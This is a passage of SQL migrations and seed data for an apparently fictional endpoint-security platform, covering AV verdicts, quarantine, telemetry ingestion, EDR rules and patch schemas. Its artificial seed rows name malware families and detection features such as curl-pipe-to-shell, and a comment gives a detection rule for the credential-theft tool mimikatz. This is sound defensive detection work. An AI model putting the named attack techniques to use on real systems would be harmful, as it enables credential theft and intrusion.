  insert into endpoint_state (host_id, tenant_id, policy_id, state,
    realtime_active, behavioral_active, ml_active, selfprotect_active,
    signature_version, signature_updated_at, model_version, engine_version,
    detections_total, detections_7d, quarantine_count, last_scan_at, last_scan_result)
  values
   (h1, t_acme, pol_srv,'protected', true,true,true,true,
    '2026.07.29.01', now() - interval '3 hours','static-2026.07.1','4.2.1',
    142, 3, 1, now() - interval '9 hours','clean'),
   (h2, t_acme, pol_srv,'protected', true,true,true,true,
    '2026.07.29.01', now() - interval '4 hours','static-2026.07.1','4.2.1',
    88, 1, 0, now() - interval '11 hours','clean'),
   -- deliberately stale content so the posture view has something to flag
   (h3, t_acme, pol_srv,'degraded', true,true,false,true,
    '2026.07.21.02', now() - interval '190 hours','static-2026.06.3','4.1.9',
    301, 12, 4, now() - interval '3 days','threats_found'),
   (h4, t_acme, pol_dev,'protected', true,true,true,true,
    '2026.07.29.01', now() - interval '2 hours','static-2026.07.1','4.2.1',
    17, 0, 0, now() - interval '20 hours','clean'),
   (h5, t_acme, pol_dev,'protected', true,true,true,true,
    '2026.07.29.01', now() - interval '6 hours','static-2026.07.1','4.2.1',
    9, 1, 1, now() - interval '30 hours','clean');

  update endpoint_state set tamper_attempts = 2 where host_id = h3;

  -- ------------------------------------------------------ model deployments --
  insert into av_model_deployment (tenant_id, model_id, ring, observed_fp_rate,
                                   observed_verdicts, promoted_by) values
   (t_acme, m_static,     'fleet',  0.0079, 184203, p_ravi),
   (t_acme, m_static_old, 'retired',0.0091, 902114, p_ravi),
   (t_acme, m_beh,        'broad',  0.0402,  41880, p_ravi),
   -- release candidate deliberately regressing so the rollback check has work
   (t_acme, m_beh_rc,     'canary', 0.0910,    412, p_ravi),
   (t_nova, m_static,     'fleet',  0.0081,  12044, null);

  -- ------------------------------------------------------------- verdicts ---
  insert into av_verdict (tenant_id, host_id, model_id, engine, sha256, file_name,
                          file_path, verdict, confidence, features, shadow_mode,
                          action_taken, latency_ms, threat_name, created_at) values
   (t_acme, h3, m_static,'static_ml',
    '4b8a1e93c7d5f2a0b6e4c8d1f3a5b7c9e2d4f6a8b0c2e4d6f8a0b2c4e6d8f0a2',
    'invoice_2026.exe','C:\Users\Public\Downloads\','malicious',97,
    '[{"feature":"entropy_section_text","weight":0.31},
      {"feature":"imports_cryptoapi","weight":0.24},
      {"feature":"no_valid_signature","weight":0.18},
      {"feature":"packed_upx_variant","weight":0.15},
      {"feature":"writes_startup_key","weight":0.12}]'::jsonb,
    false,'quarantine',34,'Ransom.Conti', now() - interval '6 hours'),
   (t_acme, h1, m_static,'static_ml',
    '9d1c4f8a2b3e5d7c1a0f6e8b4d2c9a7f3e5b1d8c6a4f2e0b9d7c5a3f1e8b6d4c',
    'update_helper.dll','C:\Windows\Temp\','malicious',93,
    '[{"feature":"reflective_load_stub","weight":0.29},
      {"feature":"anti_debug_present","weight":0.22},
      {"feature":"c2_string_pattern","weight":0.21},
      {"feature":"no_valid_signature","weight":0.16},
      {"feature":"tiny_import_table","weight":0.12}]'::jsonb,
    false,'quarantine',28,'Trojan.Generic.KD', now() - interval '2 days'),
   (t_acme, h5, m_beh_rc,'behavioral',
    '2fd7a4c1e8b5f2d9a6c3e0b7d4f1a8c5e2b9d6f3a0c7e4b1d8f5a2c9e6b3d0f7',
    'brew_postinstall.sh','/opt/homebrew/','suspicious',68,
    '[{"feature":"spawns_curl_pipe_sh","weight":0.41},
      {"feature":"modifies_launchagents","weight":0.33},
      {"feature":"unsigned_script","weight":0.26}]'::jsonb,
    true,'none (shadow)',112,'PUA.BundleInstaller', now() - interval '4 hours'),
   (t_acme, h4, m_static,'static_ml',
    'e10b3f7a9c2d5b8e1a4f7c0d3b6e9a2f5c8d1b4e7a0f3c6d9b2e5a8f1c4d7b0e',
    'libcuda.so.1','/usr/lib/x86_64-linux-gnu/','clean',3,
    '[{"feature":"valid_vendor_signature","weight":-0.44},
      {"feature":"high_prevalence","weight":-0.31}]'::jsonb,
    false,'allow',12,null, now() - interval '1 hour');

  -- ----------------------------------------------------------- quarantine ---
  insert into quarantine_item (tenant_id, host_id, file_path, file_name, file_size,
                               sha256, threat_name, engine, verdict, state,
                               storage_ref, quarantined_at, expires_at) values
   (t_acme, h3,'C:\Users\Public\Downloads\','invoice_2026.exe', 284117,
    '4b8a1e93c7d5f2a0b6e4c8d1f3a5b7c9e2d4f6a8b0c2e4d6f8a0b2c4e6d8f0a2',
    'Ransom.Conti','static_ml','malicious','quarantined',
    'quar://acme/h3/4b8a1e93', now() - interval '6 hours', now() + interval '24 days'),
   (t_acme, h1,'C:\Windows\Temp\','update_helper.dll', 91240,
    '9d1c4f8a2b3e5d7c1a0f6e8b4d2c9a7f3e5b1d8c6a4f2e0b9d7c5a3f1e8b6d4c',
    'Trojan.Generic.KD','static_ml','malicious','quarantined',
    'quar://acme/h1/9d1c4f8a', now() - interval '2 days', now() + interval '28 days'),
   (t_acme, h5,'/Users/Shared/','installer.pkg', 1204880,
    '2fd7a4c1e8b5f2d9a6c3e0b7d4f1a8c5e2b9d6f3a0c7e4b1d8f5a2c9e6b3d0f7',
    'PUA.BundleInstaller','reputation','pup','quarantined',
    'quar://acme/h5/2fd7a4c1', now() - interval '9 days', now() + interval '21 days');

  -- ------------------------------------------------------------ exclusions --
  insert into scan_exclusion (tenant_id, policy_id, kind, pattern, os_family,
                              justification, owner_id, expires_on, approved_by, created_by) values
   (t_acme, pol_srv,'path','D:\SQLData\*','{windows}',
    'SQL Server data files - vendor guidance KB-4471', p_ravi,
    current_date + 60, p_ravi, p_ravi),
   (t_acme, pol_dev,'path','/var/lib/docker/overlay2/*','{linux}',
    'Container layer churn causes scan storms - CHG-2210', p_ravi,
    current_date + 30, p_ravi, p_ravi),
   -- already expired, so the expiry job has something to sweep
   (t_acme, pol_std,'extension','.tmp','{windows,linux,macos}',
    'Temporary measure during migration - should have lapsed', p_ravi,
    current_date - 5, p_ravi, p_ravi);

  -- ---------------------------------------------------------- tamper events --
  insert into tamper_event (tenant_id, host_id, kind, actor, blocked, detail, occurred_at) values
   (t_acme, h3,'service_stop','NT AUTHORITY\SYSTEM via psexec', true,
    '{"service":"citadel-agent","source_process":"psexec.exe"}'::jsonb,
    now() - interval '5 hours'),
   (t_acme, h3,'file_delete','DOMAIN\contractor01', true,
    '{"path":"C:\\Program Files\\Citadel\\agent.exe"}'::jsonb,
    now() - interval '5 hours');

  -- --------------------------------------------------------------- scans ----
  insert into scan_job (tenant_id, host_id, kind, state, files_scanned, threats_found,
                        coverage_pct, started_at, completed_at, duration_s) values
   (t_acme, h1,'scheduled','completed', 412883, 0, 99.8,
    now() - interval '9 hours', now() - interval '8 hours', 3402),
   (t_acme, h3,'scheduled','completed', 388120, 4, 97.2,
    now() - interval '3 days', now() - interval '3 days' + interval '52 minutes', 3120),
   (t_acme, h4,'on_demand','running', 88420, 0, null,
    now() - interval '11 minutes', null, null);

  -- ------------------------------------------------------------ dashboards --
  insert into dashboard (tenant_id, name, slug, role_default, is_builtin, is_shared, layout)
   values (t_acme,'SOC Operations','soc-operations','Security Officer', true, true,
           '{"cols":12,"rowHeight":80}'::jsonb)
   returning id into d_soc;

  insert into dashboard (tenant_id, name, slug, role_default, is_builtin, is_shared, layout)
   values (t_acme,'Executive Summary','executive','Super Admin', true, true,
           '{"cols":12,"rowHeight":80}'::jsonb)
   returning id into d_exec;

  insert into dashboard_widget (dashboard_id, kind, title, source, params, position,
                                refresh_seconds, drill_to, required_permission) values
   (d_soc,'counter','Protected endpoints','endpoint.posture','{"field":"protected"}',
    '{"x":0,"y":0,"w":3,"h":1}', 60,'/endpoints?state=protected','endpoint.view'),
   (d_soc,'counter','At risk','endpoint.posture','{"field":"at_risk","severity":"critical"}',
    '{"x":3,"y":0,"w":3,"h":1}', 60,'/endpoints?state=at_risk','endpoint.view'),
   (d_soc,'counter','Content stale','endpoint.posture','{"field":"content_stale","severity":"warning"}',
    '{"x":6,"y":0,"w":3,"h":1}', 300,'/endpoints?filter=stale','endpoint.view'),
   (d_soc,'counter','Quarantined items','endpoint.quarantine_count','{}',
    '{"x":9,"y":0,"w":3,"h":1}', 300,'/quarantine','endpoint.view'),
   (d_soc,'timeseries','Detections (7 days)','av.detections_timeseries','{"days":7}',
    '{"x":0,"y":1,"w":8,"h":3}', 300,'/detections','aav.view'),
   (d_soc,'distribution','Detections by engine','av.detections_by_engine','{"days":7}',
    '{"x":8,"y":1,"w":4,"h":3}', 300,'/detections','aav.view'),
   (d_soc,'status_grid','Endpoint posture','endpoint.posture_grid','{}',
    '{"x":0,"y":4,"w":12,"h":3}', 60,'/endpoints','endpoint.view'),
   (d_soc,'table','Recent tamper attempts','endpoint.tamper_recent','{"limit":10}',
    '{"x":0,"y":7,"w":6,"h":3}', 120,'/endpoints/tamper','endpoint.view'),
   (d_soc,'table','Model deployment status','av.model_status','{}',
    '{"x":6,"y":7,"w":6,"h":3}', 300,'/ai/models','aav.view');

  insert into dashboard_widget (dashboard_id, kind, title, source, params, position,
                                refresh_seconds, drill_to, required_permission) values
   (d_exec,'gauge','Protection coverage','endpoint.coverage','{"target":99}',
    '{"x":0,"y":0,"w":4,"h":2}', 900,'/endpoints','endpoint.view'),
   (d_exec,'counter','Threats blocked (30d)','av.blocked_count','{"days":30}',
    '{"x":4,"y":0,"w":4,"h":2}', 900,'/detections','aav.view'),
   (d_exec,'counter','Seats in use','license.utilisation','{}',
    '{"x":8,"y":0,"w":4,"h":2}', 900,'/licensing','license.manage'),
   (d_exec,'timeseries','Detection trend (90 days)','av.detections_timeseries','{"days":90}',
    '{"x":0,"y":2,"w":12,"h":3}', 3600,'/detections','aav.view');
end $$;

```


## `20260729000800_telemetry.sql`

```sql
-- ============================================================================
-- CITADEL — 0800 TELEMETRY PIPELINE
--
-- The substrate EDR, SIEM and XDR are built on. Deliberately separated from the
-- audit ledger: audit is small, immutable and kept for years; telemetry is huge,
-- downsampled and kept for days. Mixing them means either paying audit-grade
-- durability for telemetry volume, or accepting telemetry-grade loss for audit.
--
-- Production runs ClickHouse behind the same interface (see lib/telemetry.mjs).
-- This PostgreSQL implementation is the reference and the test target.
-- ============================================================================
set search_path = citadel, public;

do $$ begin
  create type telemetry_kind as enum
    ('process','file','registry','network','module','auth','dns','script');
  create type rollup_grain   as enum ('raw','minute','hour','day');
exception when duplicate_object then null; end $$;

-- ==========================================================================
-- RAW TELEMETRY — partitioned by day so expiry is a DETACH, not a DELETE
-- ==========================================================================
create table telemetry_event (
  tenant_id   uuid not null,
  host_id     uuid not null,
  ts          timestamptz not null default now(),
  kind        telemetry_kind not null,
  seq         bigint not null,
  -- common dimensions, promoted out of the payload so they can be indexed
  process_name text,
  process_pid  integer,
  parent_name  text,
  parent_pid   integer,
  user_name    text,
  file_path    text,
  file_hash    text,
  remote_ip    inet,
  remote_port  integer,
  direction    text,
  command_line text,
  payload      jsonb not null default '{}',
  -- ingestion bookkeeping
  ingested_at  timestamptz not null default now(),
  primary key (tenant_id, ts, host_id, seq)
) partition by range (ts);

create index telemetry_host_ts   on telemetry_event (host_id, ts desc);
create index telemetry_hash      on telemetry_event (tenant_id, file_hash) where file_hash is not null;
create index telemetry_remote_ip on telemetry_event (tenant_id, remote_ip) where remote_ip is not null;
create index telemetry_process   on telemetry_event (tenant_id, process_name, ts desc);
create index telemetry_payload   on telemetry_event using gin (payload jsonb_path_ops);

-- Partition management. Retention expiry detaches and drops a whole day in
-- milliseconds; a DELETE over a billion rows would not finish.
create or replace function telemetry_ensure_partition(p_day date)
returns text language plpgsql as $$
declare name text;
begin
  name := format('telemetry_event_%s', to_char(p_day, 'YYYYMMDD'));
  if not exists (select 1 from pg_class where relname = name) then
    execute format(
      'create table %I partition of telemetry_event for values from (%L) to (%L)',
      name, p_day, p_day + 1);
  end if;
  return name;
end $$;

create or replace function telemetry_provision(p_days_ahead integer default 3)
returns integer language plpgsql as $$
declare i integer; n integer := 0;
begin
  for i in 0 .. p_days_ahead loop
    perform telemetry_ensure_partition((current_date + i)::date);
    n := n + 1;
  end loop;
  return n;
end $$;

create or replace function telemetry_expire(p_retain_days integer default 7)
returns table (dropped text) language plpgsql as $$
declare r record; cutoff date := current_date - p_retain_days;
begin
  for r in
    select c.relname from pg_class c
      join pg_inherits i on i.inhrelid = c.oid
      join pg_class p on p.oid = i.inhparent
     where p.relname = 'telemetry_event'
       and c.relname ~ '^telemetry_event_\d{8}$'
       and to_date(right(c.relname, 8), 'YYYYMMDD') < cutoff
  loop
    execute format('drop table if exists %I', r.relname);
    dropped := r.relname; return next;
  end loop;
end $$;

select telemetry_provision(3);

-- ==========================================================================
-- ROLLUPS — raw 7d, minute 30d, hour 90d. Queries pick the coarsest grain
-- that satisfies the requested window.
-- ==========================================================================
create table telemetry_rollup (
  tenant_id   uuid not null references tenant(id) on delete cascade,
  host_id     uuid not null,
  bucket      timestamptz not null,
  grain       rollup_grain not null,
  kind        telemetry_kind not null,
  event_count bigint not null default 0,
  unique_processes integer not null default 0,
  unique_files integer not null default 0,
  unique_remotes integer not null default 0,
  bytes_out   bigint not null default 0,
  bytes_in    bigint not null default 0,
  primary key (tenant_id, host_id, grain, bucket, kind)
);
create index telemetry_rollup_time on telemetry_rollup (tenant_id, grain, bucket desc);

create or replace function telemetry_rollup_build(
  p_tenant uuid, p_grain rollup_grain, p_from timestamptz, p_to timestamptz)
returns integer language plpgsql as $$
declare n integer; unit text;
begin
  unit := case p_grain when 'minute' then 'minute'
                       when 'hour'   then 'hour'
                       else 'day' end;
  insert into telemetry_rollup
    (tenant_id, host_id, bucket, grain, kind, event_count,
     unique_processes, unique_files, unique_remotes, bytes_out, bytes_in)
  select tenant_id, host_id, date_trunc(unit, ts), p_grain, kind, count(*),
         count(distinct process_name), count(distinct file_hash),
         count(distinct remote_ip),
         coalesce(sum((payload->>'bytes_out')::bigint), 0),
         coalesce(sum((payload->>'bytes_in')::bigint), 0)
    from telemetry_event
   where tenant_id = p_tenant and ts >= p_from and ts < p_to
   group by tenant_id, host_id, date_trunc(unit, ts), kind
  on conflict (tenant_id, host_id, grain, bucket, kind) do update
    set event_count = excluded.event_count,
        unique_processes = excluded.unique_processes,
        unique_files = excluded.unique_files,
        unique_remotes = excluded.unique_remotes,
        bytes_out = excluded.bytes_out,
        bytes_in = excluded.bytes_in;
  get diagnostics n = row_count;
  return n;
end $$;

-- Ingestion health. A pipeline that drops events silently is worthless, so the
-- gap detector is part of the schema rather than an afterthought.
create table telemetry_ingest_state (
  tenant_id   uuid not null references tenant(id) on delete cascade,
  host_id     uuid not null references host(id) on delete cascade,
  last_seq    bigint not null default 0,
  last_ts     timestamptz,
  events_total bigint not null default 0,
  gaps_detected integer not null default 0,
  last_gap_at timestamptz,
  spool_replays integer not null default 0,
  primary key (tenant_id, host_id)
);

/**
 * Ingest a batch. Returns accepted count and any sequence gap observed.
 * Agents spool locally and replay in order, so a gap means genuine loss and
 * must be surfaced — never silently tolerated.
 */
create or replace function telemetry_ingest(
  p_tenant uuid, p_host uuid, p_events jsonb)
returns table (accepted integer, gap_from bigint, gap_to bigint)
language plpgsql as $$
declare
  v_last bigint; v_min bigint; v_max bigint; v_n integer := 0; e jsonb;
begin
  select last_seq into v_last from telemetry_ingest_state
   where tenant_id = p_tenant and host_id = p_host;
  if v_last is null then
    insert into telemetry_ingest_state (tenant_id, host_id) values (p_tenant, p_host);
    v_last := 0;
  end if;

  select min((x->>'seq')::bigint), max((x->>'seq')::bigint)
    into v_min, v_max from jsonb_array_elements(p_events) x;
  if v_min is null then
    return query select 0, null::bigint, null::bigint; return;
  end if;

  perform telemetry_ensure_partition(current_date);

  for e in select * from jsonb_array_elements(p_events) loop
    insert into telemetry_event
      (tenant_id, host_id, ts, kind, seq, process_name, process_pid,
       parent_name, parent_pid, user_name, file_path, file_hash,
       remote_ip, remote_port, direction, command_line, payload)
    values (p_tenant, p_host,
            coalesce((e->>'ts')::timestamptz, now()),
            (e->>'kind')::telemetry_kind,
            (e->>'seq')::bigint,
            e->>'process_name', (e->>'process_pid')::integer,
            e->>'parent_name', (e->>'parent_pid')::integer,
            e->>'user_name', e->>'file_path', e->>'file_hash',
            (e->>'remote_ip')::inet, (e->>'remote_port')::integer,
            e->>'direction', e->>'command_line',
            coalesce(e->'payload', '{}'::jsonb))
    on conflict do nothing;
    v_n := v_n + 1;
  end loop;

  update telemetry_ingest_state
     set last_seq = greatest(last_seq, v_max),
         last_ts = now(),
         events_total = events_total + v_n,
         gaps_detected = gaps_detected + case when v_min > v_last + 1 then 1 else 0 end,
         last_gap_at = case when v_min > v_last + 1 then now() else last_gap_at end
   where tenant_id = p_tenant and host_id = p_host;

  return query select v_n,
    case when v_min > v_last + 1 then v_last + 1 else null end,
    case when v_min > v_last + 1 then v_min - 1 else null end;
end $$;

-- ==========================================================================
-- EDR
-- ==========================================================================
do $$ begin
  create type detection_state as enum
    ('new','triaging','confirmed','contained','resolved','false_positive');
  create type rule_state      as enum ('draft','testing','enabled','disabled');
exception when duplicate_object then null; end $$;

create table edr_rule (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  name         text not null,
  description  text,
  severity     text not null check (severity in ('low','medium','high','critical')),
  os_family    os_family[] not null default '{windows,linux,macos}',
  -- {"all":[{"field":"process_name","op":"eq","value":"mimikatz.exe"}]}
  expression   jsonb not null,
  mitre        text[] not null default '{}',
  state        rule_state not null default 'draft',
  version      integer not null default 1,
  -- EDR-BR-06: rules must be backtested before fleet enablement
  backtested_at timestamptz,
  backtest_hits integer,
  backtest_window_days integer,
  created_by   uuid references principal(id),
  created_at   timestamptz not null default now(),
  updated_at   timestamptz not null default now(),
  unique (tenant_id, name)
);
create index edr_rule_active on edr_rule (tenant_id, state) where state = 'enabled';

create table edr_rule_version (
  id          bigserial primary key,
  rule_id     uuid not null references edr_rule(id) on delete cascade,
  version     integer not null,
  expression  jsonb not null,
  severity    text not null,
  changed_by  uuid references principal(id),
  changed_at  timestamptz not null default now(),
  unique (rule_id, version)
);

create table edr_detection (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  host_id      uuid references host(id) on delete set null,
  rule_id      uuid references edr_rule(id) on delete set null,
  rule_version integer,
  severity     text not null check (severity in ('low','medium','high','critical')),
  title        text not null,
  -- EDR-BR-03: MITRE mapping or an explicit unmapped justification
  mitre        text[] not null default '{}',
  unmapped_reason text,
  process_name text,
  process_pid  integer,
  command_line text,
  file_hash    text,
  remote_ip    inet,
  user_name    text,
  evidence     jsonb not null default '{}',
  state        detection_state not null default 'new',
  assigned_to  uuid references principal(id),
  detected_at  timestamptz not null default now(),
  triaged_at   timestamptz,
  resolved_at  timestamptz,
  resolved_by  uuid references principal(id),
  disposition  text,
  constraint mitre_or_reason check
    (array_length(mitre,1) > 0 or unmapped_reason is not null)
);
create index edr_detection_time on edr_detection (tenant_id, detected_at desc);
create index edr_detection_open on edr_detection (tenant_id, state)
  where state in ('new','triaging','confirmed');
create index edr_detection_host on edr_detection (host_id, detected_at desc);

create table edr_response (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  detection_id uuid references edr_detection(id) on delete set null,
  host_id      uuid not null references host(id) on delete cascade,
  action       text not null check (action in
                 ('kill_process','quarantine_file','isolate_host','release_host',
                  'delete_persistence','collect_artifact','open_shell','shell_command')),
  target       text,
  -- EDR-BR-04: containment must preserve the management channel
  preserves_management boolean not null default true,
  requested_by uuid references principal(id),
  state        text not null default 'queued'
               check (state in ('queued','dispatched','succeeded','failed')),
  result       jsonb,
  error        text,
  created_at   timestamptz not null default now(),
  completed_at timestamptz
);
create index edr_response_host on edr_response (host_id, created_at desc);

-- EDR-BR-05: evidence under legal hold survives retention expiry
create table edr_evidence (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  detection_id uuid references edr_detection(id) on delete set null,
  host_id      uuid references host(id) on delete set null,
  kind         text not null check (kind in
                 ('file','memory','process_list','network_state','registry','log','timeline')),
  storage_ref  text not null,
  sha256       text,
  size_bytes   bigint,
  collected_by uuid references principal(id),
  collected_at timestamptz not null default now(),
  legal_hold   boolean not null default false,
  hold_by      uuid references principal(id),
  expires_at   timestamptz
);
create index edr_evidence_detection on edr_evidence (detection_id);

-- Shell sessions are recorded in full; EDR-BR-02.
create table edr_shell_session (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  host_id      uuid not null references host(id) on delete cascade,
  analyst_id   uuid references principal(id),
  started_at   timestamptz not null default now(),
  ended_at     timestamptz,
  command_count integer not null default 0
);

create table edr_shell_command (
  id          bigserial primary key,
  session_id  uuid not null references edr_shell_session(id) on delete cascade,
  sequence    integer not null,
  command     text not null,
  output      text,
  exit_code   integer,
  executed_at timestamptz not null default now(),
  unique (session_id, sequence)
);

-- ==========================================================================
-- RLS
-- ==========================================================================
do $$
declare t text;
  tt text[] := array['telemetry_rollup','telemetry_ingest_state','edr_rule',
                     'edr_detection','edr_response','edr_evidence','edr_shell_session'];
begin
  foreach t in array tt loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or tenant_id = current_tenant())
      with check (is_service_role() or tenant_id = current_tenant())$f$, t);
  end loop;
end $$;

-- telemetry_event is partitioned; policy applies to the parent
alter table telemetry_event enable row level security;
drop policy if exists tenant_isolation on telemetry_event;
create policy tenant_isolation on telemetry_event
  using (is_service_role() or tenant_id = current_tenant())
  with check (is_service_role() or tenant_id = current_tenant());

do $$
declare i int;
  child text[][] := array[
    array['edr_rule_version','edr_rule','rule_id'],
    array['edr_shell_command','edr_shell_session','session_id']
  ];
begin
  for i in 1 .. array_length(child,1) loop
    execute format('alter table %I enable row level security', child[i][1]);
    execute format('drop policy if exists tenant_isolation on %I', child[i][1]);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or exists (
        select 1 from %I p where p.id = %I.%I and p.tenant_id = current_tenant()))
      with check (is_service_role() or exists (
        select 1 from %I p where p.id = %I.%I and p.tenant_id = current_tenant()))$f$,
      child[i][1], child[i][2], child[i][1], child[i][3],
      child[i][2], child[i][1], child[i][3]);
  end loop;
end $$;

-- ==========================================================================
-- FUNCTIONS
-- ==========================================================================

/** Rule expression evaluator, reusing the same JSON grammar as access rules. */
create or replace function edr_eval(expr jsonb, ev jsonb)
returns boolean language sql immutable as $$
  select case
    when expr is null then false
    when expr ? 'all' then not exists (
      select 1 from jsonb_array_elements(expr->'all') c where not edr_eval(c, ev))
    when expr ? 'any' then exists (
      select 1 from jsonb_array_elements(expr->'any') c where edr_eval(c, ev))
    when expr ? 'not' then not edr_eval(expr->'not', ev)
    when expr->>'op' = 'eq'       then lower(ev->>(expr->>'field')) = lower(expr->>'value')
    when expr->>'op' = 'ne'       then lower(ev->>(expr->>'field')) is distinct from lower(expr->>'value')
    when expr->>'op' = 'contains' then position(lower(expr->>'value') in lower(coalesce(ev->>(expr->>'field'),''))) > 0
    when expr->>'op' = 'regex'    then coalesce(ev->>(expr->>'field'),'') ~* (expr->>'value')
    when expr->>'op' = 'in'       then lower(ev->>(expr->>'field')) in (
                                        select lower(jsonb_array_elements_text(expr->'value')))
    when expr->>'op' = 'exists'   then ev ? (expr->>'field')
    when expr->>'op' = 'gt'       then (ev->>(expr->>'field'))::numeric > (expr->>'value')::numeric
    else false
  end;
$$;

/**
 * EDR-FR-08: backtest a rule against history before enabling it.
 * Returns the hits it would have produced, so the analyst sees the noise level
 * BEFORE the fleet does.
 */
create or replace function edr_backtest(
  p_tenant uuid, p_expression jsonb, p_days integer default 7)
returns table (hits integer, sample jsonb, hosts integer, first_hit timestamptz,
               last_hit timestamptz)
language sql stable as $$
  with matched as (
    select t.host_id, t.ts, to_jsonb(t) - 'payload' as ev
      from telemetry_event t
     where t.tenant_id = p_tenant
       and t.ts > now() - (p_days || ' days')::interval
       and edr_eval(p_expression, to_jsonb(t))
     limit 5000)
  select count(*)::int,
         coalesce(jsonb_agg(ev order by ts desc)
                  filter (where ev is not null), '[]'::jsonb) -> 0,
         count(distinct host_id)::int,
         min(ts), max(ts)
    from matched;
$$;

/** Run enabled rules over a window and raise detections. */
create or replace function edr_evaluate_rules(
  p_tenant uuid, p_since timestamptz default now() - interval '5 minutes')
returns integer language plpgsql as $$
declare r record; t record; n integer := 0;
begin
  for r in select * from edr_rule
            where tenant_id = p_tenant and state = 'enabled'
  loop
    for t in select * from telemetry_event
              where tenant_id = p_tenant and ts >= p_since
                and edr_eval(r.expression, to_jsonb(telemetry_event))
              limit 500
    loop
      -- do not re-raise the same rule for the same process instance
      if exists (select 1 from edr_detection d
                  where d.tenant_id = p_tenant and d.rule_id = r.id
                    and d.host_id = t.host_id and d.process_pid = t.process_pid
                    and d.detected_at > p_since) then
        continue;
      end if;
      insert into edr_detection
        (tenant_id, host_id, rule_id, rule_version, severity, title, mitre,
         process_name, process_pid, command_line, file_hash, remote_ip,
         user_name, evidence, detected_at)
      values (p_tenant, t.host_id, r.id, r.version, r.severity, r.name, r.mitre,
              t.process_name, t.process_pid, t.command_line, t.file_hash,
              t.remote_ip, t.user_name,
              jsonb_build_object('telemetry_seq', t.seq, 'kind', t.kind,
                                 'parent_name', t.parent_name,
                                 'parent_pid', t.parent_pid),
              t.ts);
      n := n + 1;
    end loop;
  end loop;
  return n;
end $$;

/**
 * EDR-FR-03: reconstruct process ancestry from telemetry.
 * Walks parent links upward from the detected process.
 */
create or replace function edr_process_tree(
  p_tenant uuid, p_host uuid, p_pid integer, p_at timestamptz default now())
returns table (depth integer, pid integer, name text, parent_pid integer,
               command_line text, user_name text, ts timestamptz)
language sql stable as $$
  with recursive seed as (
    select t.process_pid as pid, t.process_name as name, t.parent_pid,
           t.command_line, t.user_name, t.ts
      from telemetry_event t
     where t.tenant_id = p_tenant and t.host_id = p_host
       and t.process_pid = p_pid and t.kind = 'process'
       and t.ts <= p_at
     order by t.ts desc limit 1
  ), proc as (
    select 0 as depth, pid, name, parent_pid, command_line, user_name, ts
      from seed
    union all
    select p.depth + 1, t.process_pid, t.process_name, t.parent_pid,
           t.command_line, t.user_name, t.ts
      from proc p
      join lateral (
        select * from telemetry_event t2
         where t2.tenant_id = p_tenant and t2.host_id = p_host
           and t2.process_pid = p.parent_pid and t2.kind = 'process'
           and t2.ts <= p_at
         order by t2.ts desc limit 1) t on true
     where p.depth < 12 and p.parent_pid is not null
  )
  select * from proc order by depth desc;
$$;

/** Telemetry coverage and gaps, so a clean timeline is never mistaken for silence. */
create or replace function edr_coverage(p_tenant uuid)
returns table (hosts integer, reporting integer, gaps integer,
               events_24h bigint, oldest_event timestamptz)
language sql stable as $$
  select (select count(*)::int from host where tenant_id = p_tenant),
         (select count(*)::int from telemetry_ingest_state
           where tenant_id = p_tenant and last_ts > now() - interval '15 minutes'),
         (select coalesce(sum(gaps_detected),0)::int from telemetry_ingest_state
           where tenant_id = p_tenant),
         (select count(*) from telemetry_event
           where tenant_id = p_tenant and ts > now() - interval '24 hours'),
         (select min(ts) from telemetry_event where tenant_id = p_tenant);
$$;

create or replace view v_edr_detection as
select d.*, h.hostname, h.os_family, r.name as rule_name, r.mitre as rule_mitre,
       p.display_name as assigned_name,
       extract(epoch from (coalesce(d.triaged_at, now()) - d.detected_at))::int as time_to_triage_s,
       extract(epoch from (coalesce(d.resolved_at, now()) - d.detected_at))::int as time_to_resolve_s
  from edr_detection d
  left join host h on h.id = d.host_id
  left join edr_rule r on r.id = d.rule_id
  left join principal p on p.id = d.assigned_to;

```


## `20260729000900_posture.sql`

```sql
-- ============================================================================
-- CITADEL — 0900 POSTURE
-- Patch Management (PTM) · Vulnerability Management (VLM) · Reporting (RPT)
-- ============================================================================
set search_path = citadel, public;

do $$ begin
  create type patch_severity as enum ('low','moderate','important','critical');
  create type patch_state    as enum ('available','approved','deploying','installed','failed','rolled_back','superseded');
  create type ring_state     as enum ('pending','deploying','soaking','completed','halted');
  create type finding_state  as enum ('open','remediating','resolved','accepted','false_positive');
exception when duplicate_object then null; end $$;

-- ==========================================================================
-- PATCH MANAGEMENT
-- ==========================================================================
create table patch (
  id            uuid primary key default gen_random_uuid(),
  vendor_id     text not null,                -- KB5034441, USN-6584-1, etc.
  title         text not null,
  vendor        text not null,
  product       text,
  os_family     os_family[] not null default '{windows}',
  severity      patch_severity not null,
  cves          text[] not null default '{}',
  released_on   date not null,
  requires_reboot boolean not null default false,
  supersedes    text[] not null default '{}',
  size_bytes    bigint,
  rollback_supported boolean not null default true,
  kb_url        text,
  unique (vendor_id, vendor)
);
create index patch_severity_idx on patch (severity, released_on desc);
create index patch_cve_idx on patch using gin (cves);

-- Deployment rings. PTM-BR-01: test, pilot, broad with automatic halt.
create table patch_ring (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  name        text not null,
  sequence    integer not null,
  soak_hours  integer not null default 24,
  -- automatic halt threshold; PTM-BR-03
  halt_failure_pct numeric(5,2) not null default 10.0,
  auto_promote boolean not null default true,
  unique (tenant_id, name),
  unique (tenant_id, sequence)
);

create table patch_ring_member (
  ring_id uuid not null references patch_ring(id) on delete cascade,
  host_id uuid not null references host(id) on delete cascade,
  primary key (ring_id, host_id)
);

create table maintenance_window (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  name        text not null,
  -- 0=Sunday .. 6=Saturday
  days        smallint[] not null default '{0,6}',
  start_time  time not null default '22:00',
  end_time    time not null default '02:00',
  timezone    text not null default 'Asia/Kolkata',
  unique (tenant_id, name)
);

create table patch_deployment (
  id            uuid primary key default gen_random_uuid(),
